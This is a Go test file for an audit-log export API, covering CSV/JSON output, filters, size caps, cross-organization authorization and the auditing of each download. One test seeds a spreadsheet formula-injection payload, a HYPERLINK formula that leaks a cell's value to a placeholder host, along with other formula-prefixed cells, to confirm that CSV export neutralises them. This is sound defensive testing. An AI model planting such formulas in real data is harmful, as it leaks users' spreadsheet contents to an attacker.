package httpapi_test

import (
	"bytes"
	"encoding/csv"
	"encoding/json"
	"net/http"
	"net/url"
	"reflect"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"

	"github.com/JoshSLawrence/lookout-v3/server/internal/api"
	"github.com/JoshSLawrence/lookout-v3/server/internal/audit"
)

func exportPath(slug string, query url.Values) string {
	return "/api/v1/orgs/" + slug + "/audit/export?" + query.Encode()
}

// readCSV parses a CSV download into its header and rows, checking that
// every row has a cell per column.
func readCSV(t *testing.T, res *response) (header []string, rows [][]string) {
	t.Helper()
	records, err := csv.NewReader(bytes.NewReader(res.Body)).ReadAll()
	if err != nil {
		t.Fatalf("the download isn't CSV: %v\n%s", err, res.Body)
	}
	if len(records) == 0 {
		t.Fatal("the CSV has no header row")
	}
	return records[0], records[1:]
}

// column returns the cells of the column named name.
func column(t *testing.T, header []string, rows [][]string, name string) []string {
	t.Helper()
	i := slices.Index(header, name)
	if i < 0 {
		t.Fatalf("the CSV has no %s column: %v", name, header)
	}
	out := make([]string, len(rows))
	for j, r := range rows {
		out[j] = r[i]
	}
	return out
}

// exportsRecorded counts the downloads of an Organization's audit log that
// it has audited.
func exportsRecorded(t *testing.T, h *harness, slug string) int {
	t.Helper()
	var n int
	if err := h.pool.QueryRow(t.Context(), `SELECT count(*) FROM audit_entries e JOIN organizations o ON o.id = e.organization_id
		WHERE o.slug = $1 AND e.action = $2`, slug, string(audit.AuditLogExported)).Scan(&n); err != nil {
		t.Fatal(err)
	}
	return n
}

var exportFileName = regexp.MustCompile(`^attachment; filename="lookout-audit-contoso-\d{8}T\d{6}Z\.(csv|json)"$`)

// TestAuditExport checks that a download holds what the audit log shows
// under the same filters, in both formats, and that each download is
// audited.
func TestAuditExport(t *testing.T) {
	parallel(t)
	f := newAuditFixture(t)
	for _, tc := range []struct {
		name  string
		query url.Values
	}{
		{"no filter", url.Values{}},
		{"group and Team", url.Values{"group": {"rotation"}, "teamId": {f.payments.String()}}},
		{"the system", url.Values{"actor": {"system"}}},
		{"an Account and a date range", url.Values{
			"actor": {f.avery.accountID.String()},
			"from":  {f.beforeAll.UTC().Format(time.RFC3339Nano)}, "to": {f.afterAll.UTC().Format(time.RFC3339Nano)},
		}},
		{"nothing matches", url.Values{"teamId": {uuid.NewString()}}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			want := f.list(t, tc.query, audit.MaxPageSize)
			before := exportsRecorded(t, f.h, "contoso")

			q := with(tc.query, "format", "json")
			res := f.h.get(f.avery.Client, exportPath("contoso", q))
			wantStatus(t, res, http.StatusOK)
			if ct := res.Header.Get("Content-Type"); ct != "application/json" {
				t.Errorf("Content-Type %q, want application/json", ct)
			}
			if cd := res.Header.Get("Content-Disposition"); !exportFileName.MatchString(cd) {
				t.Errorf("Content-Disposition %q isn't an attachment named for the Organization", cd)
			}
			got := decode[[]api.AuditEntry](t, res)
			if got == nil {
				t.Fatal("the JSON download isn't an array")
			}
			// The first download's own record is newer than the second's
			// snapshot, so leave records of downloads out of the comparison.
			if !reflect.DeepEqual(withoutExports(got), withoutExports(want)) {
				t.Errorf("the JSON download differs from the audit log:\ngot  %v\nwant %v", actionsOf(got), actionsOf(want))
			}

			res = f.h.get(f.avery.Client, exportPath("contoso", with(tc.query, "format", "csv")))
			wantStatus(t, res, http.StatusOK)
			if ct := res.Header.Get("Content-Type"); ct != "text/csv; charset=utf-8" {
				t.Errorf("Content-Type %q, want text/csv; charset=utf-8", ct)
			}
			if cd := res.Header.Get("Content-Disposition"); !exportFileName.MatchString(cd) {
				t.Errorf("Content-Disposition %q isn't an attachment named for the Organization", cd)
			}
			header, rows := readCSV(t, res)
			wantHeader := []string{
				"id", "at", "actorType", "actorId", "actorDisplayName", "actingRole", "action",
				"targetType", "targetId", "appRegistrationId", "teamId", "entraTenantId", "details",
			}
			if !slices.Equal(header, wantHeader) {
				t.Fatalf("CSV header %v, want %v", header, wantHeader)
			}
			wantIDs := idsOf(withoutExports(want))
			var gotIDs []string
			for i, id := range column(t, header, rows, "id") {
				if column(t, header, rows, "action")[i] != string(audit.AuditLogExported) {
					gotIDs = append(gotIDs, id)
				}
			}
			if !slices.Equal(gotIDs, wantIDs) {
				t.Errorf("CSV ids %v, want %v", gotIDs, wantIDs)
			}
			byID := map[string]api.AuditEntry{}
			for _, e := range want {
				byID[e.Id] = e
			}
			for _, r := range rows {
				e, ok := byID[r[0]]
				if !ok {
					continue
				}
				name, actorID := "", ""
				if e.Actor.Account != nil {
					name, actorID = e.Actor.Account.DisplayName, e.Actor.Account.Id.String()
				}
				var details map[string]any
				if err := json.Unmarshal([]byte(r[12]), &details); err != nil {
					t.Errorf("entry %s: details %q aren't JSON: %v", e.Id, r[12], err)
				}
				wantRow := []string{
					e.Id, e.At.UTC().Format(time.RFC3339Nano), string(e.Actor.Type), actorID, name, string(e.ActingRole), e.Action,
					e.Target.Type, e.Target.Id, uuidCell(e.AppRegistrationId), uuidCell(e.TeamId), uuidCell(e.EntraTenantId),
				}
				if !slices.Equal(r[:12], wantRow) || !reflect.DeepEqual(details, e.Details) {
					t.Errorf("CSV row %v\nwant %v %v", r, wantRow, e.Details)
				}
			}

			// Each download is audited, with its format, filters and count.
			if n := exportsRecorded(t, f.h, "contoso"); n != before+2 {
				t.Fatalf("%d downloads audited, want %d", n-before, 2)
			}
			last := f.list(t, url.Values{"action": {string(audit.AuditLogExported)}}, 1)[0]
			if last.Actor.Account == nil || last.Actor.Account.Id != f.avery.accountID || last.ActingRole != api.AuditEntryActingRoleOrganizationAdmin ||
				last.Target.Type != audit.TargetOrganization {
				t.Errorf("the download's record is %+v, want Avery as Organization admin, on the Organization", last)
			}
			wantFilters := map[string]any{}
			for k := range tc.query {
				wantFilters[k] = tc.query.Get(k)
			}
			// A Team that isn't the Organization's is recorded as unknown.
			if tc.name == "nothing matches" {
				wantFilters["teamId"] = audit.UnknownID
			}
			wantDetails := map[string]any{"format": "csv", "filters": wantFilters, "entries": float64(len(rows))}
			if !reflect.DeepEqual(last.Details, wantDetails) {
				t.Errorf("the download's record has details %v, want %v", last.Details, wantDetails)
			}
		})
	}

	// The download records itself, so the audit log shows it.
	if !slices.Contains(actionsOf(f.list(t, nil, audit.MaxPageSize)), string(audit.AuditLogExported)) {
		t.Error("the audit log doesn't show the downloads")
	}
}

// withoutExports is entries without the downloads' records, never nil.
func withoutExports(entries []api.AuditEntry) []api.AuditEntry {
	out := []api.AuditEntry{}
	for _, e := range entries {
		if e.Action != string(audit.AuditLogExported) {
			out = append(out, e)
		}
	}
	return out
}

func uuidCell(id *uuid.UUID) string {
	if id == nil {
		return ""
	}
	return id.String()
}

// TestAuditExportErrors checks the downloads that can't be made.
func TestAuditExportErrors(t *testing.T) {
	parallel(t)
	f := newAuditFixture(t)
	for _, q := range []string{
		"format=csv&group=nonsense",
		"format=json&action=nothing.happened",
		"format=csv&from=" + url.QueryEscape(f.afterAll.Format(time.RFC3339Nano)) + "&to=" + url.QueryEscape(f.beforeAll.Format(time.RFC3339Nano)),
	} {
		wantError(t, f.h.get(f.avery.Client, "/api/v1/orgs/contoso/audit/export?"+q), http.StatusBadRequest, "bad_request")
	}
	h := newHarness(t, harnessOptions{invalidRequests: true, pool: f.h.pool})
	b := h.signedIn("operator")
	for _, q := range []string{"", "format=xlsx", "format=csv&actor=nobody", "format=csv&teamId=not-a-uuid"} {
		wantStatus(t, h.get(b.Client, "/api/v1/orgs/contoso/audit/export?"+q), http.StatusBadRequest)
	}
	if n := exportsRecorded(t, f.h, "contoso"); n != 0 {
		t.Errorf("%d downloads that failed were audited", n)
	}
}

// TestAuditExportAuthorization sends every kind of Account, and nobody, to
// download an Organization's audit log: only its Organization admins may,
// and only the downloads made are audited.
func TestAuditExportAuthorization(t *testing.T) {
	parallel(t)
	f := newAuditFixture(t)
	h := f.h
	// Blake is on Payments. Dana owns Billing, as a plain member.
	dana := h.join(f.avery, "contoso", "invitee")
	wantStatus(t, h.addTeamMember(f.avery, "contoso", f.billing, dana.accountID, api.TeamRoleOwner), http.StatusCreated)
	// Northwind's Organization admin is Mallory, who isn't in Contoso.
	// Avery, a Platform operator, created it and left.
	h.createOrg(f.avery, "Northwind", "northwind")
	mallory := h.join(f.avery, "northwind", "spoofer")
	wantStatus(t, h.setRole(f.avery, "northwind", mallory.accountID, api.RoleAdmin), http.StatusOK)
	wantStatus(t, h.call(f.avery, http.MethodDelete, "/api/v1/orgs/northwind/members/"+f.avery.accountID.String(), nil), http.StatusNoContent)
	signedOut := newBrowser(t, h.srv)

	q := url.Values{"format": {"csv"}}
	for _, tc := range []struct {
		who    string
		client *http.Client
		slug   string
		status int
		code   string
	}{
		{"an Organization admin who's a Platform operator", f.avery.Client, "contoso", http.StatusOK, ""},
		{"an Organization admin", mallory.Client, "northwind", http.StatusOK, ""},
		{"a Team member", f.blake.Client, "contoso", http.StatusForbidden, "organization_admin_required"},
		{"a Team owner", dana.Client, "contoso", http.StatusForbidden, "organization_admin_required"},
		{"an Organization admin of another Organization", mallory.Client, "contoso", http.StatusNotFound, "organization_not_found"},
		{"a Platform operator who isn't a member", f.avery.Client, "northwind", http.StatusNotFound, "organization_not_found"},
		{"nobody signed in", signedOut, "contoso", http.StatusUnauthorized, "unauthorized"},
	} {
		t.Run(tc.who, func(t *testing.T) {
			before := exportsRecorded(t, h, tc.slug)
			res := h.get(tc.client, exportPath(tc.slug, q))
			if tc.status == http.StatusOK {
				wantStatus(t, res, http.StatusOK)
				if n := exportsRecorded(t, h, tc.slug); n != before+1 {
					t.Errorf("%d downloads audited, want 1", n-before)
				}
				return
			}
			wantError(t, res, tc.status, tc.code)
			if n := exportsRecorded(t, h, tc.slug); n != before {
				t.Errorf("a refused download was audited")
			}
		})
	}
}

// TestAuditExportCap checks that a download holds at most
// audit.MaxExportEntries entries, and that the error for more says how to
// get under it.
func TestAuditExportCap(t *testing.T) {
	parallel(t)
	h := newHarness(t, harnessOptions{})
	avery := h.signedIn("operator")
	org := h.createOrg(avery, "Contoso", "contoso")
	// Creating the Organization wrote one entry. Fill the log to the cap,
	// with entries from yesterday.
	var have int
	if err := h.pool.QueryRow(t.Context(), `SELECT count(*) FROM audit_entries WHERE organization_id = $1`, org.Id).Scan(&have); err != nil {
		t.Fatal(err)
	}
	if _, err := h.pool.Exec(t.Context(), `INSERT INTO audit_entries (organization_id, acting_role, action, target_type, target_id, created_at)
		SELECT $1, 'system', 'connection.rotated', 'entra_tenant', g::text, now() - interval '1 day'
		FROM generate_series(1, $2::int) g`, org.Id, audit.MaxExportEntries-have); err != nil {
		t.Fatal(err)
	}

	// Exactly the cap downloads whole.
	res := h.get(avery.Client, exportPath("contoso", url.Values{"format": {"csv"}}))
	wantStatus(t, res, http.StatusOK)
	if _, rows := readCSV(t, res); len(rows) != audit.MaxExportEntries {
		t.Fatalf("the download has %d entries, want %d", len(rows), audit.MaxExportEntries)
	}
	res = h.get(avery.Client, exportPath("contoso", url.Values{"format": {"json"}, "group": {"connections"}}))
	wantStatus(t, res, http.StatusOK)
	if got := decode[[]api.AuditEntry](t, res); len(got) != audit.MaxExportEntries-have {
		t.Fatalf("the JSON download has %d entries, want %d", len(got), audit.MaxExportEntries-have)
	}

	// That download's own record takes the log past the cap.
	for _, format := range []string{"csv", "json"} {
		res := h.get(avery.Client, exportPath("contoso", url.Values{"format": {format}}))
		wantError(t, res, http.StatusBadRequest, "audit_export_too_large")
		if msg := decode[api.Error](t, res).Message; !strings.Contains(msg, "10,000") || !strings.Contains(msg, "Narrow the date range") {
			t.Errorf("the message %q doesn't say what the cap is and how to get under it", msg)
		}
	}
	if n := exportsRecorded(t, h, "contoso"); n != 2 {
		t.Errorf("%d downloads audited, want only the 2 made", n)
	}

	// Narrowing the date range, as it says, gets under it.
	q := url.Values{"format": {"csv"}, "from": {time.Now().Add(-time.Hour).UTC().Format(time.RFC3339Nano)}}
	res = h.get(avery.Client, exportPath("contoso", q))
	wantStatus(t, res, http.StatusOK)
	header, rows := readCSV(t, res)
	if got := column(t, header, rows, "action"); len(got) != have+2 || !slices.Equal(got[:2], []string{"audit_log.exported", "audit_log.exported"}) {
		t.Errorf("the download since an hour ago holds %v, want the 2 downloads and the %d entries before the seed", got, have)
	}
}

// TestAuditExportEscaping checks that CSV cells keep what they hold,
// Unicode, quotes, commas and line breaks included, except that a cell a
// spreadsheet would run as a formula is neutralised. JSON is left as is.
func TestAuditExportEscaping(t *testing.T) {
	parallel(t)
	f := newAuditFixture(t)
	var orgID uuid.UUID
	if err := f.h.pool.QueryRow(t.Context(), `SELECT id FROM organizations WHERE slug = 'contoso'`).Scan(&orgID); err != nil {
		t.Fatal(err)
	}
	// Blake, who acts in one of the entries below, has a display name
	// that's a formula.
	formulaName := `=HYPERLINK("https://contoso.example/?leak="&A1,"Open")`
	if _, err := f.h.pool.Exec(t.Context(), `UPDATE accounts SET display_name = $1 WHERE id = $2`, formulaName, f.blake.accountID); err != nil {
		t.Fatal(err)
	}
	cells := []struct{ target, want string }{
		{"=1+2", "'=1+2"},
		{"+SUM(A1:A9)", "'+SUM(A1:A9)"},
		{"-2+3", "'-2+3"},
		{"@SUM(A1)", "'@SUM(A1)"},
		{"\t=1+2", "'\t=1+2"},
		{"\r=1+2", "'\r=1+2"},
		{"a=1", "a=1"},
		{"Zoë 東京 🚀 Ωμέγα", "Zoë 東京 🚀 Ωμέγα"},
		{"＝1+2", "＝1+2"},
		{"comma, \"quoted\"\nand a new line", "comma, \"quoted\"\nand a new line"},
	}
	for i, c := range cells {
		actor, role := (*uuid.UUID)(nil), "system"
		if i == 0 {
			actor, role = &f.blake.accountID, "organization_admin"
		}
		if _, err := f.h.pool.Exec(t.Context(), `INSERT INTO audit_entries (organization_id, actor_account_id, acting_role, action, target_type, target_id, details)
			VALUES ($1, $2, $3, 'note.edited', 'note', $4, $5)`, orgID, actor, role, c.target, `{"note": "Ünïcödé, \"quotes\" and =formulas"}`); err != nil {
			t.Fatal(err)
		}
	}

	res := f.h.get(f.avery.Client, exportPath("contoso", url.Values{"format": {"csv"}, "action": {"note.edited"}}))
	wantStatus(t, res, http.StatusOK)
	header, rows := readCSV(t, res)
	targets := column(t, header, rows, "targetId")
	for _, c := range cells {
		if !slices.Contains(targets, c.want) {
			t.Errorf("no CSV cell holds %q, for the target %q: %q", c.want, c.target, targets)
		}
	}
	if names := column(t, header, rows, "actorDisplayName"); !slices.Contains(names, "'"+formulaName) {
		t.Errorf("the display name that's a formula isn't neutralised: %q", names)
	}
	for _, d := range column(t, header, rows, "details") {
		if strings.Contains(d, "Ünïcödé") {
			var v map[string]any
			if err := json.Unmarshal([]byte(d), &v); err != nil || v["note"] != `Ünïcödé, "quotes" and =formulas` {
				t.Errorf("details %q don't hold the note as written", d)
			}
		}
	}

	// JSON isn't a spreadsheet: it keeps every value as it is.
	res = f.h.get(f.avery.Client, exportPath("contoso", url.Values{"format": {"json"}, "action": {"note.edited"}}))
	wantStatus(t, res, http.StatusOK)
	var jsonTargets, jsonNames []string
	for _, e := range decode[[]api.AuditEntry](t, res) {
		jsonTargets = append(jsonTargets, e.Target.Id)
		if e.Actor.Account != nil {
			jsonNames = append(jsonNames, e.Actor.Account.DisplayName)
		}
	}
	for _, c := range cells {
		if !slices.Contains(jsonTargets, c.target) {
			t.Errorf("the JSON download doesn't hold the target %q as written", c.target)
		}
	}
	if !slices.Contains(jsonNames, formulaName) {
		t.Errorf("the JSON download doesn't hold the display name as written: %q", jsonNames)
	}
}

// TestAuditExportFilteredByAnotherOrganization checks that a download
// filtered by another Organization's Team, app registration, Entra tenant
// and member holds nothing of them, and that its audit entry names none of
// them anywhere: it relates to nothing but its Organization, and records
// each such filter as unknown.
func TestAuditExportFilteredByAnotherOrganization(t *testing.T) {
	parallel(t)
	f := newAuditFixture(t)
	h := f.h
	h.createOrg(f.avery, "Northwind", "northwind")
	ops := h.createTeam(f.avery, "northwind", "Northwind Ops").Id
	// Blake is in Contoso alone.
	foreignIDs := []string{f.payments.String(), f.appID.String(), f.tenantID.String(), f.blake.accountID.String()}

	for _, q := range []url.Values{
		{"format": {"csv"}, "teamId": {f.payments.String()}},
		{
			"format": {"json"}, "teamId": {f.payments.String()}, "appRegistrationId": {f.appID.String()},
			"entraTenantId": {f.tenantID.String()}, "actor": {f.blake.accountID.String()},
		},
	} {
		res := h.get(f.avery.Client, exportPath("northwind", q))
		wantStatus(t, res, http.StatusOK)
		for _, id := range foreignIDs {
			if strings.Contains(string(res.Body), id) {
				t.Errorf("Northwind's download holds Contoso's %s:\n%s", id, res.Body)
			}
		}
	}
	// Its own Team, and Avery, a member of both, are Northwind's, so
	// they're recorded as given.
	q := url.Values{"format": {"csv"}, "teamId": {ops.String()}, "actor": {f.avery.accountID.String()}}
	wantStatus(t, h.get(f.avery.Client, exportPath("northwind", q)), http.StatusOK)

	rows, err := h.pool.Query(t.Context(), `SELECT o.slug, row_to_json(e)::text, e.details
		FROM audit_entries e JOIN organizations o ON o.id = e.organization_id
		WHERE e.action = $1 ORDER BY e.id`, string(audit.AuditLogExported))
	if err != nil {
		t.Fatal(err)
	}
	defer rows.Close()
	var filters []map[string]any
	for rows.Next() {
		var slug, entry string
		var details map[string]any
		if err := rows.Scan(&slug, &entry, &details); err != nil {
			t.Fatal(err)
		}
		if slug != "northwind" {
			t.Errorf("a download's entry is in %s's audit log", slug)
		}
		// Anywhere in the entry: its related objects, its details, any
		// column.
		for _, id := range foreignIDs {
			if strings.Contains(entry, id) {
				t.Errorf("a download's entry names Contoso's %s: %s", id, entry)
			}
		}
		got, _ := details["filters"].(map[string]any)
		filters = append(filters, got)
	}
	if err := rows.Err(); err != nil {
		t.Fatal(err)
	}
	want := []map[string]any{
		{"teamId": audit.UnknownID},
		{"teamId": audit.UnknownID, "appRegistrationId": audit.UnknownID, "entraTenantId": audit.UnknownID, "actor": audit.UnknownID},
		{"teamId": ops.String(), "actor": f.avery.accountID.String()},
	}
	if !reflect.DeepEqual(filters, want) {
		t.Errorf("the downloads recorded the filters %v, want %v", filters, want)
	}

	// So nothing of them reaches Contoso: not its audit log, nor its
	// Team's Activity.
	if got := f.list(t, url.Values{"action": {string(audit.AuditLogExported)}}, audit.MaxPageSize); len(got) != 0 {
		t.Errorf("Contoso's audit log shows Northwind's downloads: %v", idsOf(got))
	}
	activity := decode[api.AuditPage](t, h.get(f.avery.Client, "/api/v1/orgs/contoso/teams/"+f.payments.String()+"/activity?limit=100"))
	if slices.Contains(actionsOf(activity.Entries), string(audit.AuditLogExported)) {
		t.Error("Payments' Activity shows Northwind's download")
	}
}
